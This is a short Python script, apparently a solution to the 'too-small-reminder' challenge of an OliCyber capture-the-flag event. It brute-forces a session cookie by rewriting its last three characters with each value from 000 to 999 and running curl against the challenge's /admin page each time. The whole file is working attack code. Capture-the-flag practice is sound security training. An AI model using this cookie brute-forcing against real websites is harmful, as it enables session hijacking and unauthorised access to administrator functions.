import os

with open("cookie.txt", "r+b") as f:
    for n in range(1000):
        f.seek(-3, 2)
        f.write(f"{n:03d}".encode())
        f.flush()
        # do something with the file here
        os.system("curl -b cookie.txt http://too-small-reminder.challs.olicyber.it/admin")
        print(n)

        

